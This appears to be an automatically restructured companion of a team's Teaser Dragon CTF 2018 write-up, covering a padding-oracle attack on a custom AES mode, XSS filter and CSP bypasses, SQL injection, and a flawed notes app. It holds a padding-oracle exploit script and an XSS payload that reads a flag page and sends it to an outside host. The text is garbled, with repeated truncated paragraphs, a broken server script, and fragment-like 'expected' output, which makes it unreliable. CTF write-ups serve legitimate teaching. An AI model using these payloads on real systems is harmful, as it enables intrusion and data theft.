# Teaser Dragon CTF 2018

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F6898B093194BEAE`
> Repository: balsn/ctf_writeup
> Original path: 20180929-teaserdragonctf/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20180929-teaserdragonctf/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `aes`
**Platform:** 20180929 Teaserdragonctf
**Difficulty:** 

## Description

This is a hello world challenge but it still takes me about 20 minutes...... because I try to use openmailbox as the registered email, only to find openmailbox.org is down....... Just login into the IRC channel and get the flag <REDACTED_FLAG>.

## Concept

This is a hello world challenge but it still takes me about 20 minutes...... because I try to use openmailbox as the registered email, only to find openmailbox.org is down....... Just login into the IRC channel and get the flag <REDACTED_FLAG>.

## Objective

Reproduce the documented solution for Teaser Dragon CTF 2018 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- AES-128-TSB
- AES-128-TSB (command 2)
- AES-128-TSB (command 3)
- Nodepad

## Tools

curl, python, pwntools, pycryptodome

## Phases

### analysis: AES-128-TSB

Here is the server's script We can exploit this by first sending a '\x00'*4 to make a become '', then send '\x30\x00\x00\x00' and input (arbitary_iv + arbitary_16bytes + arbitary_iv) to b = recv_enc(s, aes). Therefore with modifying last byte of arbitary_iv, we can get 15 possible values of last byte of decrypted arbitary_16bytes (which is handled by f1()), then simply bruteforce it out (which is handled by f2()). Now we know the decrypted value of arbitary_16bytes with arbitary_iv, so we can mo

```python
#!/usr/bin/env python2
import SocketServer
import socket
from Crypto.Cipher import AES
from Crypto.Random import get_random_bytes
from struct import pack, unpack

from secret import AES_KEY, FLAG

class CryptoError(Exception):
    pass

def split_by(data, step):
    return [data[i : i+step] for i in xrange(0, len(data), step)]

def xor(a, b):
    assert len(a) == len(b)
    return ''.join([chr(ord(ai)^ord(bi)) for ai, bi in zip(a,b)])

def pad(msg):
    byte = 16 - len(msg) % 16
    return msg + chr(byte) * byte

def unpad(msg):
    if not msg:
        return ''
    return msg[:-ord(msg[-1])]

def tsb_encrypt(aes, msg):
    msg = pad(msg)
    iv = get_random_bytes(16)
    prev_pt = iv
    prev_ct = iv
    ct = ''
    for block in split_by(msg, 16) + [iv]:
        ct_block = xor(block, prev_pt)
        print ('ct_block 1 : ', list(bytes(ct_block)))
        ct_block = aes.encrypt(ct_block)
        print ('ct_block 2 : ', list(bytes(ct_block)))
        ct_block = xor(ct_block, prev_ct)
        ct += ct_block
        prev_pt = block
        prev_ct = ct_block
    return iv + ct

def tsb_decrypt(aes, msg):
    iv, msg = msg[:16], msg[16:]
    prev_pt = iv
    prev_ct = iv
    pt = ''
    for block in split_by(msg, 16):
        pt_block = xor(block, prev_ct)
        pt_block = aes.decrypt(pt_block)
        pt_block = xor(pt_block, prev_pt)
        pt += pt_block
        prev_pt = pt_block
        prev_ct = block
    pt, mac = pt[:-16], pt[-16:]
    if mac != iv:
        raise CryptoError()
    return unpad(pt)

def send_binary(s, msg):
    s.sendall(pack(' 0:
        data = s.recv(length)
        if data == '':
            raise EOFError()
        buf += data
        length -= len(data)
    return buf

def recv_binary(s):
    size = recv_exact(s, 4)
    size = unpack('<I', size)[0]
    return recv_exact(s, size)

def recv_enc(s, aes):
    data = recv_binary(s)
    return tsb_decrypt(aes, data)

def main(s):
    aes = AES.new(AES_KEY, AES.MODE_ECB)
    try:
        while True:
            a = recv_binary(s)
            b = recv_enc(s, aes)
            if a == b:
                if a == 'gimme_flag':
                    send_enc(s, aes, FLAG)
                else:
                    # Invalid request, send some random garbage instead of the
                    # flag :)
                    send_enc(s, aes, get_random_bytes(len(FLAG)))
            else:
                send_binary(s, 'Looks like you don\'t know the secret key? Too bad.')
    except (CryptoError, EOFError):
        pass

class TaskHandler(SocketServer.BaseRequestHandler):
    def handle(self):
        main(self.request)

if __name__ == '__main__':
    SocketServer.ThreadingTCPServer.allow_reuse_address = True
    server = SocketServer.ThreadingTCPServer(('0.0.0.0', 1337), TaskHandler)
    server.serve_forever()
```

### analysis: AES-128-TSB (command 2)

Here is the server's script We can exploit this by first sending a '\x00'*4 to make a become '', then send '\x30\x00\x00\x00' and input (arbitary_iv + arbitary_16bytes + arbitary_iv) to b = recv_enc(s, aes). Therefore with modifying last byte of arbitary_iv, we can get 15 possible values of last byte of decrypted arbitary_16bytes (which is handled by f1()), then simply bruteforce it out (which is handled by f2()). Now we know the decrypted value of arbitary_16bytes with arbitary_iv, so we can mo

```python
# find out all numbers y i.e. 0 <= y ^ x_i < 16 for some x_i in x
def guess(x):
	ret = []
	for i in range(256):
		y = (np.array([i ^ j for j in x]) < 16).all()
		if(y):
			ret.append(y)
	return ret
    
# r = pwn.remote(host, port)
# partial_flag means "arbitary_16bytes" here
# new_payload means first 15 bytes of "arbitary_iv", I use '\x00'*15 here
def f1():
	total = []
	counter = 15
	trying = -1
	while(counter):
		trying += 1
		print (trying)
		# first let a == ''
		r.send('\x00'*4)

		# now try all possible padding length (a.k.a. the last
		# byte of decrypted msg of b) to find out possible value 			# of last byte of decrypted msg of b
		r.send('\x30\x00\x00\x00')
		r.send(new_payload + chr(trying) + partial_flag[:15] + chr(ord(partial_flag[-1]) ^ trying ^ ord(last_payload)) + new_payload + chr(trying))
		size = unpack('<I', r.recv(4))[0]
		x = r.recv(size)
		if('Looks' in x):
			# which means padding size <= 15
			total.append(trying)
			counter -= 1
	return (total)

ret1 = f1()

# bruteforce to find out what exactly last byte of decrypted msg is
def f2(pos):
	for trying in pos:
		for length in range(256):
			print (length)
			# let a become chr(length)
			r.send('\x01\x00\x00\x00')
			r.send(chr(length))
			# try to find out what is last byte of
			# decrypted msg
			r.send('\x30\x00\x00\x00')
			r.send(new_payload + chr(trying) + partial_flag[:15] + chr(ord(partial_flag[-1]) ^ trying ^ ord(last_payload)) + new_payload + chr(trying))
			size = unpack('<I', r.recv(4))[0]
			x = r.recv(size)
			if('Looks' not in x):
				# which means after unpadding the msg
				# become one byte and its value is
				# exactly chr(length)
				return (length, trying)
ret2_1, ret2_2 = f2(guess(ret1))
```

### analysis: AES-128-TSB (command 3)

Here is the server's script We can exploit this by first sending a '\x00'*4 to make a become '', then send '\x30\x00\x00\x00' and input (arbitary_iv + arbitary_16bytes + arbitary_iv) to b = recv_enc(s, aes). Therefore with modifying last byte of arbitary_iv, we can get 15 possible values of last byte of decrypted arbitary_16bytes (which is handled by f1()), then simply bruteforce it out (which is handled by f2()). Now we know the decrypted value of arbitary_16bytes with arbitary_iv, so we can mo

```python
# gradually bruteforce each byte of decrypted msg
def f3(start, end):
	payload = chr(start)
	for testing in [14, 13, 12, 11, 10, 9, 8, 7, 6, 5, 4, 3, 2, 1]:
		trying = end ^ testing
		for length in range(256):
			print (length)
			# let a become payload + chr(length)
			r.send(chr(16 - testing) + '\x00'*3)
			r.send(payload + chr(length))
			
			# fix (16 - testing)th byte of decrypted msg and
			# bruteforce it
			r.send('\x30\x00\x00\x00')
			sending = new_payload + chr(trying) + partial_flag[:15] + chr(ord(partial_flag[-1]) ^ trying ^ ord(last_payload))  + new_payload + chr(trying)
			r.send(sending)
			size = unpack('<I', r.recv(4))[0]
			x = r.recv(size)
			if('Looks' not in x):
				# the (16 - testing)th byte of decrypted
				# msg is exactly chr(length)
				payload += chr(length)
				print ('now payload : ', [ord(i) for i in payload])
				print ('payload length : ', len(payload))
				break
	# this is the final decrypted msg
	print ([ord(i) for i in payload])
# since ret2_2 can make the padding length become 15, the value of last
# byte of decrypted msg is exacly ret2_2 ^ 15
ret3 = f3(ret2_1, ret2_2 ^ 15)
```

### analysis: Nodepad

Solved by sasdf. Written by bookgin. Thanks to @10sec for the clever JSON bypass technique. The challenge description clearly indicates that we need to bypass the CSP. The first thing is to XSS. There is an API that we can add a new note, but a XSS filter is presented, filtering <>. I've stuck here for long because I cannot bypass this filter.

```javascript
router.post('/new', async (req, res) => {
  const regex = /[<>]/;

  let errors = []; 
  if (regex.test(req.body.title)) {
    errors.push('Title is invalid');
  }

  if (regex.test(req.body.content)) {
    errors.push('Content is invalid');
  }

  if (errors.length !== 0) {
    return res.render('new', {errors});
  }

  const result = await req.db.get `INSERT INTO notes (title, content, user_id) VALUES (${req.body.title}, ${req.body.content}, ${req.session.userId}) RETURNING id`;
  if (result) {
    return res.redirect(`/notes/${result.id}`);
  } else {
    res.render('new', {errors: [`Error occurred while saving your note`]});
  }
});
```

### exploitation: Bypass XSS WAF Method 1: JSON-encoded Request

In the app.js, the express app server is using JSON parser. Therefore we can send a nested JSON object in the request and then req.body.title will become a javascript object. By explicitly specifying the content type, we send a JSON nested object in the request. The title can bypass the regex check since req.body.title is an object {"A":"yo"}. Thanks to @10sec for the clever JSON bypass technique again! However our team member @sasdf bypasses the WAF using SQL injection.

```javascript
app.use(logger('dev'));
app.use(express.json());
app.use(express.urlencoded({ extended: false }));
```

### exploitation: Bypass XSS WAF Method 1: JSON-encoded Request (command 2)

In the app.js, the express app server is using JSON parser. Therefore we can send a nested JSON object in the request and then req.body.title will become a javascript object. By explicitly specifying the content type, we send a JSON nested object in the request. The title can bypass the regex check since req.body.title is an object {"A":"yo"}. Thanks to @10sec for the clever JSON bypass technique again! However our team member @sasdf bypasses the WAF using SQL injection.

```javascript
(async () => {
  const rawResponse = await fetch('http://nodepad.hackable.software:3000/notes/new', {
    method: 'POST',
    headers: {'Content-Type': 'application/json'},
    body: JSON.stringify({"_csrf": "uXw9wsrT-cckWEy1fAO90289t9tOt56309BQ", "title": {"A":"yo"}, "content": "A"})
  });
  const content = await rawResponse;
  console.log(content);
})();
```

### exploitation: Bypass XSS WAF Method 2: SQL Injection

@sasdf's eagle eyes quickly found that there is SQL injection vulnerability. They use tagged string template for SQL query to prevent injection, like this: Thus even if the req.body.name contains single quotes, for example '='', the pool.query will execute the query string SELECT * FROM users WHERE name = $1. $1 means the first element of params, so I think it's not possble to perform SQL injection. But they put an extra parenthesis in route notes/:noteId/pin:

```javascript
const wrap = function(func) {
  return function(parts, ...values) {
    return func.call(this, parts.reduce ? parts.reduce( ([id, acc], x) => { return id === 0 ? [1, x] : [id+1, `${acc} \$${id} ${x}`]; }, [0, ''])[1] : parts, values);
  };  
};

const db = {                                                                                                           
  run: wrap(async (query, params) => {
    try {
      return await pool.query(query, params);
    } catch (error) {
      return {rows: [], error};
    }
  }),

  all: wrap(async (query, params) => {
    return (await db.run(query, ...params)).rows;
  }),

  get: wrap(async (query, params) => {
    return (await db.all(query, ...params))[0];
  })

};

await req.db.get `SELECT * FROM users WHERE name = ${req.body.name}`;
```

### exploitation: Bypass XSS WAF Method 2: SQL Injection (command 2)

@sasdf's eagle eyes quickly found that there is SQL injection vulnerability. They use tagged string template for SQL query to prevent injection, like this: Thus even if the req.body.name contains single quotes, for example '='', the pool.query will execute the query string SELECT * FROM users WHERE name = $1. $1 means the first element of params, so I think it's not possble to perform SQL injection. But they put an extra parenthesis in route notes/:noteId/pin:

```javascript
await req.db.run(`UPDATE notes SET pinned = ${req.body.value}::boolean WHERE id = ${req.params.noteId}`);
```

### exploitation: Bypass CSP

The server-side CSP: We can use https://csp-evaluator.withgoogle.com/ to help validate the CSP. Due to the connect-src, we cannot send a cross-origin request. However, the script-src and base-url is not set properly. Either way can be used to bypass the CSP. I'll use script-src to bypass the CSP here. For base-uri please refer to this writeup. Since script-src is not limited to self, we can load javascript from our own website. Additionally, we can even dynamically load javascript from specify U

```javascript
app.use((req, res, next) => {
  res.set('X-XSS-Protection', '0');
  res.set('Content-Security-Policy', `
    default-src 'none';
    script-src 'nonce-${res.locals.nonce}' 'strict-dynamic';
    style-src 'self' https://stackpath.bootstrapcdn.com/bootstrap/4.1.3/css/bootstrap.min.css;
    img-src 'self';
    connect-src 'self';
    frame-src https://www.google.com/recaptcha/;
    form-action 'self';
  `.replace(/\n/g, ''));
  next();
});
```

### exploitation: Bypass CSP (command 2)

The server-side CSP: We can use https://csp-evaluator.withgoogle.com/ to help validate the CSP. Due to the connect-src, we cannot send a cross-origin request. However, the script-src and base-url is not set properly. Either way can be used to bypass the CSP. I'll use script-src to bypass the CSP here. For base-uri please refer to this writeup. Since script-src is not limited to self, we can load javascript from our own website. Additionally, we can even dynamically load javascript from specify U

```javascript
(async () => {
  const rawResponse = await fetch('http://nodepad.hackable.software:3000/notes/new', {
    method: 'POST',
    headers: {
      'Accept': 'application/json',
      'Content-Type': 'application/json'
    },
    body: JSON.stringify({"_csrf": "MHADRFbE-bArsw8pA-f5ZUGpqUM7lMMh_Qfw", "title": {"a":' //'}, "content": "Balsn"})
  });
  const content = await rawResponse;

  console.log(content);
})();
```

### exploitation: Bypass CSP (command 3)

The server-side CSP: We can use https://csp-evaluator.withgoogle.com/ to help validate the CSP. Due to the connect-src, we cannot send a cross-origin request. However, the script-src and base-url is not set properly. Either way can be used to bypass the CSP. I'll use script-src to bypass the CSP here. For base-uri please refer to this writeup. Since script-src is not limited to self, we can load javascript from our own website. Additionally, we can even dynamically load javascript from specify U

```javascript
$.get('flag', function(text) {
        $.ajax({
                url: "http://example.com/?flag="+text.match('alert-success.>(.*)')[1],
                dataType: 'script'
        }); 
});
// <REDACTED_FLAG>
```

### analysis: 3NTERPRISE s0lution

The server code (some parts are omitted): In the website, we can register an account and login. We are able to add a new note. The note is then XOR encrypted with user's key. Since there is access control when showing the note, we quickly note that note No. 1 is created by admin. However, that note is XOR encrypted with admin's key. So let's take a further analysis of the code: 1. To login, we need first /login/user and then /login/auth 2. backend.cache_save() is used to save the cached key when

```python
@app.route('/reg', methods=['POST'])
def do_register_post():
  params = get_required_params("POST", ['login', 'passwd', 'solve'])
  good_sum = flask.session.get(K_CAPTCHA, -1)
  if CAPTCHA_ENABLED and params['solve'] != good_sum:
    add_msg('U fail at math ;-(')
  n = sql_session.query(model.Users).filter_by(username=params.get('login')).count()
  if n > 0:
    add_msg("User already exists !")
    return do_render()

  user = model.Users(
    username=params.get('login'),
    password=<REDACTED_SECRET>'passwd')),
    motd="",
  )
  sql_session.add(user)
  sql_session.commit()
  backend.setup_user(params.get('login'))
  add_msg("User created ! login now !")
  return do_render()

@app.route('/login/user', methods=['POST'])
def do_login_user_post():
  username = get_required_params("POST", ['login'])['login']
  backend.cache_save(
    sid=flask.session.sid,
    value=backend.get_key_for_user(username)
  )
  state = backend.check_user_state(username)
  if state > 0:
    add_msg("user has {} state code ;/ contact backend admin ... ".format(state))
    return do_render()
  flask.session[K_LOGGED_IN] = False
  flask.session[K_AUTH_USER] = username

  return do_302("/login/auth")

@app.route("/login/auth", methods=['POST'])
def do_auth_post():
  flask.session[K_LOGGED_IN] = False
  username = flask.session.get(K_AUTH_USER)
  params = get_required_params("POST", ["password", "token"])
  hashed = backend.password_hash(params['password'])
  record = sql_session.query(model.Users).filter_by(
    username=username,
    password=<REDACTED_SECRET>,
  ).first()
  if record is None:
    add_msg("Fail to login. Bad user or password :-( ", style="warning")
    return do_render()
  # well .. not implemented yet
  if 1 == 0 and not backend.check_token(username, token=1):
    add_msg("Fail to verify 2FA !")
    return do_render()
  flask.session[K_LOGGED_IN] = True
  flask.session[K_LOGGED_USER] = record.username
  return do_302("/home/")

def loginzone(func):
  @functools.wraps(func)
  def _wrapper(*a, **kw):
    if flask.session.get(K_LOGGED_IN):
      return func(*a, **kw)
    else:
      add_msg("Dude ! U R NOT logged in.")
      do_logout()
      return do_render()

  return _wrapper

@app.route("/home/")
@loginzone
def do_home():
  print(flask.session.sid)
  print(backend.cache_load(sid=flask.session.sid))
  perms = backend.check_permisions(flask.session.get(K_LOGGED_USER))
  return do_render(view="home.html", perms=perms)

@app.route("/note/list")
@loginzone
def do_note_list():
  cnt = sql_session.query(model.Notes).count()
  cur = flask.session.get(K_LOGGED_USER)
  notes = sql_session.query(model.Notes).filter_by(username=cur).order_by("id").limit(10).all()
  return do_render(view="notelist.html", notes=notes, notes_count=cnt)

@app.route("/note/getkey")
@loginzone
def do_note_getkey():
  return flask.jsonify(dict(
    key=backend.get_key_for_user(flask.session.get(K_AUTH_USER))
  ))

@app.route("/note/show/")
@loginzone
def do_note_show(idx):
  note = sql_session.query(model.Notes).filter_by(id=idx).first()
  # note = xor_note(note)
  return do_render(view="noteshow.html", note=note)

@app.route("/note/add", methods=['GET'])
@loginzone
def do_note_add_form():
  return do_render(view="addnote.html")

@app.route("/note/add", methods=['POST'])
@loginzone
def do_note_add_post():
  text = get_required_params("POST", ["text"])["text"]
  key = backend.cache_load(flask.session.sid)
  if key is None:
    raise WebException("Cached key")
  text = backend.xor_1337_encrypt(
    data=text,
    key=key,
  )
  note = model.Notes(
    username=flask.session[K_LOGGED_USER],
    message=backend.hex_encode(text),
  )
  sql_session.add(note)
  sql_session.commit()
  add_msg("Done !")
  return do_render()
```

**Expected:** showing the note, we quickly note that note No.

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20180929-teaserdragonctf/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20180929-teaserdragonctf/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
